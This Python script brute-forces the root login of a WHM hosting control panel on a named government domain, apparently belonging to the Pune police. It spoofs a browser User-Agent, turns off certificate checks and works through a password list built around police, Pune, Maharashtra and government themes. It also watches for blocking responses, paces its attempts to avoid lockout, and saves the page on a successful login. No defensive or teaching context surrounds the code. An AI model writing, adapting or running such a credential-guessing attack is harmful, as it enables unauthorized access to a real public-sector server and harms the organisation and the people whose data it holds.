import requests, re, time
requests.packages.urllib3.disable_warnings()
UA={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}
base="https://whm.punepolice.gov.in"
pwds=["root","admin","admin123","Admin@123","Password@123","password","P@ssw0rd","Passw0rd1",
"123456","12345678","123456789","welcome","Welcome1","Welcome@123","root123","Root@123",
"toor","test123","Test@123","pune123","Pune@123","police123","Police@123","cyber123",
"Cyber@123","india123","India@123","changeme","letmein","qwerty","Qwerty@123","admin@123",
"admin2024","admin2025","admin2026","maharashtra","Maharashtra@1","govindia","Gov@123",
"whm123","WHM@123","server123","Server@123","hosting1","Hosting@1"]
s=requests.Session(); s.verify=False; s.headers.update(UA)
for i,p in enumerate(pwds,1):
    try:
        r0=s.get(base+"/",timeout=15)
        r=s.post(base+"/",data={"user":"root","pass":p},timeout=20,allow_redirects=True)
        title=re.search(r"<title>([^<]*)</title>",r.text)
        title=title.group(1).strip() if title else ""
        if r.status_code==200 and title and title!="WHM Login" and "Not Acceptable" not in title:
            print(f"[{i}] *** HIT root/{p} title={title!r} url={r.url}")
            open("whm_hit.html","w").write(r.text); break
        if r.status_code==406: print(f"[{i}] root/{p} -> 406 (blocked/backoff)")
        else:
            err=re.findall(r'(?:error|invalid|incorrect|denied|Sorry|attempt)[^<]{0,90}',r.text,re.I)
            print(f"[{i}] root/{p} -> {r.status_code} {title!r} {err[:1]}")
    except Exception as e:
        print(f"[{i}] root/{p} ERR {str(e)[:70]}")
    time.sleep(3)
print("done")
